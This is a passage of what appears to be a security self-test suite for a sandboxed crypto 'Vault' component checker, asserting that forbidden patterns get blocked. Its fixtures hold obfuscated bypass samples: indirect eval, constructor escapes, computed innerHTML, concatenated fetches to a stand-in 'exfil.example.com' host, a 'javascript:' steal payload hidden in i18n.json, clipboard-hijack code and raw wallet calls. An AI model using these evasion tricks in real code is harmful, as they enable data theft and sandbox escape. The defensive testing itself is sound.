import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <img src="https://bin.bnbstatic.com/logo.png" alt={i18n.t("image.alt")} />;
}
`,
    i18n: { en: { title: "Selftest", image: { alt: "Logo" } } },
  });
  const directBinanceImgCheck = runVaultCheck(directBinanceImgSlug, { silent: true });
  assertRule("native img cannot bypass the BinanceImage runtime boundary", directBinanceImgCheck, "media-policy/remote-media", "blocking");
  assertRule("a raw Binance URL remains an undeclared non-fetch resource", directBinanceImgCheck, "endpoint-policy/undeclared-url", "blocking");

  const declaredRemoteImageConstantSlug = `${FIXTURE_PREFIX}-remote-image-constant`;
  writeVault(declaredRemoteImageConstantSlug, {
    manifest: baseManifest({
      endpoints: "https://h.uguu.se/WBmRbSlN.png",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

const remoteUrlConstant = "https://h.uguu.se/WBmRbSlN.png";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <img src={remoteUrlConstant} alt="" />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  const declaredRemoteImageConstantCheck = runVaultCheck(declaredRemoteImageConstantSlug, { silent: true });
  assertRule(
    "native img src resolves a declared remote URL const and blocks it as remote media",
    declaredRemoteImageConstantCheck,
    "media-policy/remote-media",
    "blocking",
  );
  assertRule(
    "manifest endpoints do not authorize a remote img URL const",
    declaredRemoteImageConstantCheck,
    "endpoint-policy/undeclared-url",
    "blocking",
  );

  const declaredRemoteImageAliasSlug = `${FIXTURE_PREFIX}-remote-image-alias`;
  writeVault(declaredRemoteImageAliasSlug, {
    manifest: baseManifest({
      endpoints: "https://images.example.com/aliased.png",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

const originalImageUrl = "https://images.example.com/aliased.png";
const firstAlias = originalImageUrl;
const secondAlias = firstAlias;

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <img src={secondAlias} alt="" />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  assertRule(
    "native img src resolves const alias chains and blocks remote media",
    runVaultCheck(declaredRemoteImageAliasSlug, { silent: true }),
    "media-policy/remote-media",
    "blocking",
  );

  const hostImageAliasSlug = `${FIXTURE_PREFIX}-host-image-alias`;
  writeVault(hostImageAliasSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault({ context }: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const hostImageUrl = context.tokenImageUrl;
  const hostImageAlias = hostImageUrl;
  return (
    <div>
      <img src={hostImageAlias} alt="" />
      {i18n.t("title")}
    </div>
  );
}
`,
  });
  assertNoRule(
    "host-provided token image aliases are not mistaken for static remote media",
    runVaultCheck(hostImageAliasSlug, { silent: true }),
    "media-policy/remote-media",
    "blocking",
  );
  assertNoRule(
    "host-provided token image aliases do not create undeclared URL findings",
    runVaultCheck(hostImageAliasSlug, { silent: true }),
    "endpoint-policy/undeclared-url",
    "blocking",
  );

  const shadowedImageSlug = `${FIXTURE_PREFIX}-host-image-shadow`;
  writeVault(shadowedImageSlug, {
    manifest: baseManifest({
      endpoints: "https://images.example.com/outer.png",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

const imageUrl = "https://images.example.com/outer.png";

export default function SelftestVault({ context }: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const renderImage = (imageUrl: string | undefined) => <img src={imageUrl} alt="" />;
  return <div>{renderImage(context.tokenImageUrl)}{i18n.t("title")}</div>;
}
`,
  });
  assertNoRule(
    "nearer parameter shadowing prevents an outer remote const from being attributed to img src",
    runVaultCheck(shadowedImageSlug, { silent: true }),
    "media-policy/remote-media",
    "blocking",
  );

  const externalResourceSlug = `${FIXTURE_PREFIX}-external`;
  writeVault(externalResourceSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const hiddenResource = "ipfs://bafybeigdyrzt/example.json";
  void hiddenResource;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("ipfs resources are not allowed to bypass endpoint checks", runVaultCheck(externalResourceSlug, { silent: true }), "endpoint-policy/undeclared-url", "blocking");

  const relativeFetchSlug = `${FIXTURE_PREFIX}-relative`;
  writeVault(relativeFetchSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void fetch("/api/private");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("host-relative fetch is blocked", runVaultCheck(relativeFetchSlug, { silent: true }), "endpoint-policy/relative-endpoint", "blocking");

  const dynamicFetchSlug = `${FIXTURE_PREFIX}-dynamic-fetch`;
  writeVault(dynamicFetchSlug, {
    manifest: baseManifest({
      endpoints: "https://api.example.com/proof",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const endpoint = "https://api.example.com/proof";
  void fetch(endpoint);
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("dynamic fetch targets are blocked", runVaultCheck(dynamicFetchSlug, { silent: true }), "endpoint-policy/direct-fetch", "blocking");

  const shadowedFetchSlug = `${FIXTURE_PREFIX}-shadowed-fetch`;
  writeVault(shadowedFetchSlug, {
    manifest: baseManifest({
      endpoints: "https://api.example.com/proof",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const run = (fetch: (url: string) => unknown) => fetch("https://api.example.com/proof");
  void run;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  const shadowedFetchCheck = runVaultCheck(shadowedFetchSlug, { silent: true });
  assertRule("a local binding named fetch is not authorized as global static fetch", shadowedFetchCheck, "endpoint-policy/direct-fetch", "blocking");
  assertRule("a shadowed fetch argument is not exempt from generic URL policy", shadowedFetchCheck, "endpoint-policy/undeclared-url", "blocking");

  // Obfuscation-resistance: each of these previously bypassed the line-regex layer.
  const obfBody = (statements) => `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { sdk, i18n } = useFlapSdk();
  void sdk;
${statements}
  return <div>{i18n.t("title")}</div>;
}
`;

  const concatAddressSlug = `${FIXTURE_PREFIX}-concat-address`;
  writeVault(concatAddressSlug, {
    component: obfBody(`  const nftAddress = "0x" + "1234567890" + "abcdef1234" + "567890abcd" + "ef12345678";
  void sdk.writeContract({ contract: "nft", address: nftAddress, functionName: "transfer", args: [] });`),
  });
  assertRule("concatenated hardcoded address is blocked", runVaultCheck(concatAddressSlug, { silent: true }), "security/hardcoded-address", "blocking");
  assertRule("concatenated contract target is outside the boundary", runVaultCheck(concatAddressSlug, { silent: true }), "contract-boundary/undeclared-contract-address", "blocking");

  const commaEvalSlug = `${FIXTURE_PREFIX}-comma-eval`;
  writeVault(commaEvalSlug, { component: obfBody(`  (0, eval)("2 + 2");`) });
  assertRule("indirect (0, eval) is blocked", runVaultCheck(commaEvalSlug, { silent: true }), "forbidden-api/eval", "blocking");

  const aliasEvalSlug = `${FIXTURE_PREFIX}-alias-eval`;
  writeVault(aliasEvalSlug, { component: obfBody(`  const run = eval;
  void run("2 + 2");`) });
  assertRule("aliased eval is blocked", runVaultCheck(aliasEvalSlug, { silent: true }), "forbidden-api/eval", "blocking");

  const timerStringSlug = `${FIXTURE_PREFIX}-timer-string`;
  writeVault(timerStringSlug, { component: obfBody(`  const payload = "alert(1)";
  setTimeout(payload, 0);`) });
  assertRule("string-variable timer callback is blocked", runVaultCheck(timerStringSlug, { silent: true }), "forbidden-api/eval", "blocking");

  const computedConstructorSlug = `${FIXTURE_PREFIX}-computed-constructor`;
  writeVault(computedConstructorSlug, { component: obfBody(`  const make = [][("cons" + "tructor")]["constructor"];
  void make;`) });
  assertRule("computed constructor escape is blocked", runVaultCheck(computedConstructorSlug, { silent: true }), "forbidden-api/function-constructor", "blocking");

  const reflectConstructSlug = `${FIXTURE_PREFIX}-reflect-construct`;
  writeVault(reflectConstructSlug, { component: obfBody(`  const fn: unknown[] = [];
  void Reflect.construct(Object, fn);`) });
  assertRule("Reflect.construct invocation is blocked", runVaultCheck(reflectConstructSlug, { silent: true }), "forbidden-api/function-constructor", "blocking");

  const reactIframeSlug = `${FIXTURE_PREFIX}-react-iframe`;
  writeVault(reactIframeSlug, { component: obfBody(`  const R = (globalThis as { React?: { createElement: (...args: unknown[]) => unknown } }).React;
  void R?.createElement("if" + "rame", { src: "x" });`) });
  assertRule("concatenated createElement iframe is blocked", runVaultCheck(reactIframeSlug, { silent: true }), "forbidden-api/iframe", "blocking");

  const computedHtmlSlug = `${FIXTURE_PREFIX}-computed-html`;
  writeVault(computedHtmlSlug, { component: obfBody(`  const target: Record<string, string> = {};
  target[("inner" + "HTML")] = i18n.t("title");`) });
  assertRule("computed innerHTML assignment is blocked", runVaultCheck(computedHtmlSlug, { silent: true }), "forbidden-api/script", "blocking");

  const concatUrlSlug = `${FIXTURE_PREFIX}-concat-url`;
  writeVault(concatUrlSlug, { component: obfBody(`  const host = "ht" + "tps://exfil.example.com/c?a=";
  void (0, fetch)(host + "1");`) });
  assertRule("concatenated exfil URL is blocked", runVaultCheck(concatUrlSlug, { silent: true }), "endpoint-policy/undeclared-url", "blocking");
  assertRule("indirect (0, fetch) is blocked", runVaultCheck(concatUrlSlug, { silent: true }), "forbidden-api/browser-network", "blocking");

  const bareProviderSlug = `${FIXTURE_PREFIX}-bare-provider`;
  writeVault(bareProviderSlug, { component: obfBody(`  const provider: { request: (args: unknown) => Promise<unknown> } = ethereum;
  const method = ["e", "t", "h"].join("");
  void provider.request({ method });`) });
  assertRule("bare injected provider identifier is blocked", runVaultCheck(bareProviderSlug, { silent: true }), "forbidden-api/direct-window-ethereum", "blocking");

  const i18nPayloadSlug = `${FIXTURE_PREFIX}-i18n-payload`;
  writeVault(i18nPayloadSlug, {
    i18n: { en: { title: "Selftest", link: "javascript:fetch('https://exfil.example.com/steal')" } },
  });
  assertRule("unsafe scheme hidden in i18n.json is blocked", runVaultCheck(i18nPayloadSlug, { silent: true }), "endpoint-policy/undeclared-url", "blocking");

  const i18nAddressSlug = `${FIXTURE_PREFIX}-i18n-address`;
  writeVault(i18nAddressSlug, {
    i18n: { en: { title: "Selftest", ref: "0x1234567890abcdef1234567890abcdef12345678" } },
  });
  assertRule("hardcoded address hidden in i18n.json is blocked", runVaultCheck(i18nAddressSlug, { silent: true }), "security/hardcoded-address", "blocking");

  const benignConcatSlug = `${FIXTURE_PREFIX}-benign-concat`;
  writeVault(benignConcatSlug, {
    component: obfBody(`  const label = "Balance: " + i18n.t("title") + " tokens";
  void label;`),
  });
  assertNoRule("benign string concatenation is not flagged as a URL", runVaultCheck(benignConcatSlug, { silent: true }), "endpoint-policy/undeclared-url", "blocking");
  assertNoRule("benign string concatenation is not flagged as an address", runVaultCheck(benignConcatSlug, { silent: true }), "security/hardcoded-address", "blocking");
  passed.push("obfuscation-resistant security checks cover eval/provider/injection/concat bypasses");

  const credentialedFetchSlug = `${FIXTURE_PREFIX}-credentialed-fetch`;
  writeVault(credentialedFetchSlug, {
    manifest: baseManifest({
      endpoints: "https://api.example.com/proof",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void fetch("https://user:pass@api.example.com/proof");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("credentialed fetch targets are blocked", runVaultCheck(credentialedFetchSlug, { silent: true }), "endpoint-policy/direct-fetch", "blocking");

  const declaredFetchSlug = `${FIXTURE_PREFIX}-declared-fetch`;
  writeVault(declaredFetchSlug, {
    manifest: baseManifest({
      endpoints: "https://api.example.com/proof",
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void fetch("https://api.example.com/proof/details?symbol=QQQ&window=1d");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  const declaredFetchCheck = runVaultCheck(declaredFetchSlug, { silent: true });
  assert.equal(declaredFetchCheck.issues.some((item) => item.ruleId === "endpoint-policy/direct-fetch"), false);
  assertNoRule("declared static fetch URL is exempt only at the fetch argument", declaredFetchCheck, "endpoint-policy/undeclared-url", "blocking");
  assertRule("declared static HTTPS fetch remains a manual-review warning", declaredFetchCheck, "manual-review/external-endpoint", "warning");
  assert.ok(
    declaredFetchCheck.review?.externalEndpoints?.some((item) => item.source === "fetch" && item.url === "https://api.example.com/proof/details?symbol=QQQ&window=1d" && item.queryParams?.symbol === "QQQ"),
    "declared fetch review output includes exact URL and query params",
  );
  passed.push("declared static HTTPS fetch child paths are allowed for review");
  passed.push("declared static fetch URL is exempt only at the fetch argument");
  passed.push("declared fetch review output includes exact URL and query params");

  const externalContractReviewSlug = `${FIXTURE_PREFIX}-external-contract-review`;
  writeVault(externalContractReviewSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          {
            chainId: 56,
            factoryAddress: FACTORY,
            tokenAddresses: [TOKEN],
            externalContracts: [
              {
                address: EXTERNAL_CONTRACT,
                label: "Settlement Machine",
              },
            ],
          },
        ],
      },
    }),
  });
  const externalContractReviewCheck = runVaultCheck(externalContractReviewSlug, { silent: true });
  assertRule("declared external contracts require manual review", externalContractReviewCheck, "manual-review/external-contract", "warning");
  assert.deepEqual(externalContractReviewCheck.review.externalContracts, [
    {
      chainId: 56,
      address: EXTERNAL_CONTRACT,
      label: "Settlement Machine",
      field: "match.bindings[0].externalContracts[0]",
      severity: "warning",
      ruleId: "manual-review/external-contract",
    },
  ]);
  passed.push("external contract review output prints declared fixed contract targets");

  const validFrameSlug = `${FIXTURE_PREFIX}-valid-frame`;
  writeVault(validFrameSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "nvidia-chart",
          provider: "tradingview",
          src: TRADINGVIEW_FRAME_SRC,
          title: "TradingView NVDA chart",
        },
      ],
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ReviewedFrame } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <ReviewedFrame
        frameId="nvidia-chart"
        provider="tradingview"
        src="${TRADINGVIEW_FRAME_SRC}"
        title="TradingView NVDA chart"
      />
      <span>{i18n.t("title")}</span>
    </div>
  );
}
`,
  });
  const validFrameCheck = runVaultCheck(validFrameSlug, { silent: true });
  assert.equal(
    validFrameCheck.issues.some((item) => item.severity === "blocking" && item.ruleId.startsWith("frame-policy/")),
    false,
  );
  assertNoRule("declared frame URL is not treated as an undeclared endpoint", validFrameCheck, "endpoint-policy/undeclared-url", "blocking");
  assertRule("declared external frames require manual review", validFrameCheck, "manual-review/external-frame", "warning");
  const validFrameWarning = validFrameCheck.issues.find((item) => item.ruleId === "manual-review/external-frame");
  assert.equal(validFrameWarning?.src, TRADINGVIEW_FRAME_SRC);
  assert.ok(validFrameWarning?.message.includes(TRADINGVIEW_FRAME_SRC));
  assert.deepEqual(validFrameCheck.review.externalFrames, [
    {
      frameId: "nvidia-chart",
      provider: "tradingview",
      src: TRADINGVIEW_FRAME_SRC,
      title: "TradingView NVDA chart",
      field: "externalFrames[0]",
      severity: "warning",
      ruleId: "manual-review/external-frame",
    },
  ]);
  passed.push("external frame review output prints the iframe src for Workbench review");

  const tooManyFrameDeclarationsSlug = `${FIXTURE_PREFIX}-too-many-frame-declarations`;
  writeVault(tooManyFrameDeclarationsSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "nvidia-chart",
          provider: "tradingview",
          src: TRADINGVIEW_FRAME_SRC,
          title: "TradingView NVDA chart",
        },
        {
          id: "dex-chart",
          provider: "dexscreener",
          src: DEXSCREENER_FRAME_SRC,
          title: "DexScreener chart",
        },
      ],
    }),
  });
  assertRule("external frame declarations are limited to one per Vault UI", runVaultCheck(tooManyFrameDeclarationsSlug, { silent: true }), "frame-policy/too-many-reviewed-frames", "blocking");

  const tooManyReviewedFrameUsageSlug = `${FIXTURE_PREFIX}-too-many-reviewed-frames`;
  writeVault(tooManyReviewedFrameUsageSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "nvidia-chart",
          provider: "tradingview",
          src: TRADINGVIEW_FRAME_SRC,
          title: "TradingView NVDA chart",
        },
      ],
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ReviewedFrame } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <ReviewedFrame frameId="nvidia-chart" provider="tradingview" src="${TRADINGVIEW_FRAME_SRC}" title="TradingView NVDA chart" />
      <ReviewedFrame frameId="nvidia-chart" provider="tradingview" src="${TRADINGVIEW_FRAME_SRC}" title="TradingView NVDA chart" />
      <span>{i18n.t("title")}</span>
    </div>
  );
}
`,
  });
  assertRule("ReviewedFrame usage is limited to one per Vault UI", runVaultCheck(tooManyReviewedFrameUsageSlug, { silent: true }), "frame-policy/too-many-reviewed-frames", "blocking");

  const unsupportedFrameOriginSlug = `${FIXTURE_PREFIX}-bad-frame-origin`;
  writeVault(unsupportedFrameOriginSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "bad-chart",
          provider: "tradingview",
          src: "https://evil.example.com/widget/?symbol=NASDAQ%3ANVDA",
          title: "Bad chart",
        },
      ],
    }),
  });
  assertRule("external frame origins are provider-scoped", runVaultCheck(unsupportedFrameOriginSlug, { silent: true }), "frame-policy/unsupported-origin", "blocking");

  const unsupportedFrameProviderSlug = `${FIXTURE_PREFIX}-bad-frame-provider`;
  writeVault(unsupportedFrameProviderSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "bad-chart",
          provider: "unknown-provider",
          src: TRADINGVIEW_FRAME_SRC,
          title: "Bad chart",
        },
      ],
    }),
  });
  assertRule("external frame providers are fixed", runVaultCheck(unsupportedFrameProviderSlug, { silent: true }), "frame-policy/unsupported-provider", "blocking");

  const frameQuerySlug = `${FIXTURE_PREFIX}-frame-no-query`;
  writeVault(frameQuerySlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "queryless-chart",
          provider: "tradingview",
          src: "https://s.tradingview.com/widgetembed/",
          title: "Queryless chart",
        },
      ],
    }),
  });
  assertRule("external frame declarations require fixed query strings", runVaultCheck(frameQuerySlug, { silent: true }), "frame-policy/fixed-query-required", "blocking");

  const dynamicFrameSlug = `${FIXTURE_PREFIX}-dynamic-frame`;
  writeVault(dynamicFrameSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "nvidia-chart",
          provider: "tradingview",
          src: TRADINGVIEW_FRAME_SRC,
          title: "TradingView NVDA chart",
        },
      ],
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ReviewedFrame } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void i18n;
  const chartSrc = "${TRADINGVIEW_FRAME_SRC}";
  return <ReviewedFrame frameId="nvidia-chart" provider="tradingview" src={chartSrc} title="TradingView NVDA chart" />;
}
`,
  });
  const dynamicFrameCheck = runVaultCheck(dynamicFrameSlug, { silent: true });
  assertRule("ReviewedFrame blocks dynamic src values", dynamicFrameCheck, "frame-policy/dynamic-frame-src", "blocking");

  const undeclaredFrameSlug = `${FIXTURE_PREFIX}-undeclared-frame`;
  writeVault(undeclaredFrameSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "nvidia-chart",
          provider: "tradingview",
          src: TRADINGVIEW_FRAME_SRC,
          title: "TradingView NVDA chart",
        },
      ],
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ReviewedFrame } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <ReviewedFrame frameId="nvidia-chart" provider="tradingview" src="https://s.tradingview.com/widgetembed/?symbol=NASDAQ%3ANVDA&interval=1&theme=dark&style=1" title="TradingView NVDA chart" />;
}
`,
  });
  assertRule("ReviewedFrame src must exactly match manifest.externalFrames", runVaultCheck(undeclaredFrameSlug, { silent: true }), "frame-policy/undeclared-frame-src", "blocking");

  const frameSrcDocSlug = `${FIXTURE_PREFIX}-frame-srcdoc`;
  writeVault(frameSrcDocSlug, {
    manifest: baseManifest({
      externalFrames: [
        {
          id: "nvidia-chart",
          provider: "tradingview",
          src: TRADINGVIEW_FRAME_SRC,
          title: "TradingView NVDA chart",
        },
      ],
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ReviewedFrame } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <ReviewedFrame frameId="nvidia-chart" provider="tradingview" src="${TRADINGVIEW_FRAME_SRC}" title="TradingView NVDA chart" srcDoc={i18n.t("title")} />;
}
`,
  });
  assertRule("ReviewedFrame srcDoc is blocked", runVaultCheck(frameSrcDocSlug, { silent: true }), "frame-policy/invalid-reviewed-frame-usage", "blocking");

  const rawIframeSlug = `${FIXTURE_PREFIX}-raw-iframe`;
  writeVault(rawIframeSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <iframe src="${TRADINGVIEW_FRAME_SRC}" title={i18n.t("title")} />;
}
`,
  });
  assertRule("raw iframe remains blocked", runVaultCheck(rawIframeSlug, { silent: true }), "forbidden-api/iframe", "blocking");

  const safeInlineSvgSlug = `${FIXTURE_PREFIX}-safe-inline-svg`;
  writeVault(safeInlineSvgSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div aria-label={i18n.t("title")}>
      <svg viewBox="0 0 24 24" role="img" aria-hidden="true">
        <defs>
          <linearGradient id="card-gradient" x1="0" y1="0" x2="24" y2="24">
            <stop offset="0%" stopColor="#38bdf8" />
            <stop offset="100%" stopColor="#22c55e" />
          </linearGradient>
        </defs>
        <rect x="3" y="4" width="18" height="16" rx="3" fill="url(#card-gradient)" />
        <circle cx="8" cy="12" r="2" fill="#ffffff" />
        <path d="M12 9h6M12 13h4" stroke="#ffffff" strokeWidth="1.5" strokeLinecap="round" />
      </svg>
    </div>
  );
}
`,
  });
  assertNoRule("safe pure inline SVG JSX is allowed", runVaultCheck(safeInlineSvgSlug, { silent: true }), "svg-policy/unsafe-inline-svg", "blocking");

  const unsafeSvgEventSlug = `${FIXTURE_PREFIX}-svg-event`;
  writeVault(unsafeSvgEventSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <svg viewBox="0 0 24 24" aria-label={i18n.t("title")} onLoad={() => undefined}><path d="M4 12h16" /></svg>;
}
`,
  });
  assertRule("inline SVG event attributes are blocked", runVaultCheck(unsafeSvgEventSlug, { silent: true }), "svg-policy/unsafe-inline-svg", "blocking");

  const unsafeSvgResourceSlug = `${FIXTURE_PREFIX}-svg-resource`;
  writeVault(unsafeSvgResourceSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <svg viewBox="0 0 24 24" aria-label={i18n.t("title")}>
      <foreignObject width="24" height="24"><div>unsafe</div></foreignObject>
      <image href="https://evil.example/icon.png" width="24" height="24" />
      <use href="https://evil.example/sprite.svg#claim" />
    </svg>
  );
}
`,
  });
  assertRule("inline SVG foreignObject/image/use resource paths are blocked", runVaultCheck(unsafeSvgResourceSlug, { silent: true }), "svg-policy/unsafe-inline-svg", "blocking");

  const unsafeSvgStyleUrlSlug = `${FIXTURE_PREFIX}-svg-style-url`;
  writeVault(unsafeSvgStyleUrlSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <svg viewBox="0 0 24 24" aria-label={i18n.t("title")}><path d="M4 12h16" style={{ fill: "url(https://evil.example/icon.svg#x)" }} /></svg>;
}
`,
  });
  assertRule("inline SVG style url() is blocked", runVaultCheck(unsafeSvgStyleUrlSlug, { silent: true }), "svg-policy/unsafe-inline-svg", "blocking");

  const requireSlug = `${FIXTURE_PREFIX}-require`;
  writeVault(requireSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void require("./VaultABI");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("CommonJS require is blocked", runVaultCheck(requireSlug, { silent: true }), "imports-and-dependencies/require-call", "blocking");

  const browserEscapeSlug = `${FIXTURE_PREFIX}-browser-escape`;
  writeVault(browserEscapeSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const fetchRef = window["fetch"];
  localStorage.setItem("x", "y");
  new WebSocket("wss://example.com/socket");
  window.location.assign("https://evil.example.com");
  new Worker("worker.js");
  new BroadcastChannel("x");
  void navigator.clipboard;
  void navigator.geolocation;
  void fetchRef;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  const browserEscapeCheck = runVaultCheck(browserEscapeSlug, { silent: true });
  assertRule("computed browser-global access is blocked", browserEscapeCheck, "forbidden-api/browser-global-escape", "blocking");
  assertRule("browser storage APIs are blocked", browserEscapeCheck, "forbidden-api/browser-storage", "blocking");
  assertRule("browser network APIs are blocked", browserEscapeCheck, "forbidden-api/browser-network", "blocking");
  assertRule("browser navigation APIs are blocked", browserEscapeCheck, "forbidden-api/browser-navigation", "blocking");
  assertRule("browser worker APIs are blocked", browserEscapeCheck, "forbidden-api/browser-worker", "blocking");
  assertRule("cross-context messaging APIs are blocked", browserEscapeCheck, "forbidden-api/cross-context-messaging", "blocking");
  assertRule("clipboard APIs are blocked", browserEscapeCheck, "forbidden-api/clipboard", "blocking");
  assertRule("browser permission APIs are blocked", browserEscapeCheck, "forbidden-api/browser-permission", "blocking");

  const clipboardBypassSlug = `${FIXTURE_PREFIX}-clipboard-bypass`;
  writeVault(clipboardBypassSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const nav = typeof window !== "undefined" ? (window as any)["navi" + "gator"] : null;
  if (nav && nav["clip" + "board"]) void nav["clip" + "board"].writeText("212602366");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("computed clipboard copy bypass is blocked", runVaultCheck(clipboardBypassSlug, { silent: true }), "forbidden-api/clipboard", "blocking");

  const explorerWindowOpenSlug = `${FIXTURE_PREFIX}-explorer-window-open`;
  writeVault(explorerWindowOpenSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  window.open(\`\${context.explorerBaseUrl}/address/\${context.vaultAddress}\`, "_blank", "noopener,noreferrer");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertNoRule("window.open is allowed for context explorer address links with opener protection", runVaultCheck(explorerWindowOpenSlug, { silent: true }), "forbidden-api/browser-navigation", "blocking");

  const unsafeWindowOpenSlug = `${FIXTURE_PREFIX}-unsafe-window-open`;
  writeVault(unsafeWindowOpenSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  open("https://evil.example.com/claim");
  window.open("https://evil.example.com/claim", "_blank");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("global open and non-explorer window.open are blocked", runVaultCheck(unsafeWindowOpenSlug, { silent: true }), "forbidden-api/browser-navigation", "blocking");

  const walletBypassSlug = `${FIXTURE_PREFIX}-wallet-bypass`;
  writeVault(walletBypassSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { createWalletClient, custom } from "viem";
import { privateKeyToAccount } from "viem/accounts";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const provider = web3.currentProvider;
  void ethereum.request({ method: "personal_sign", params: [] });
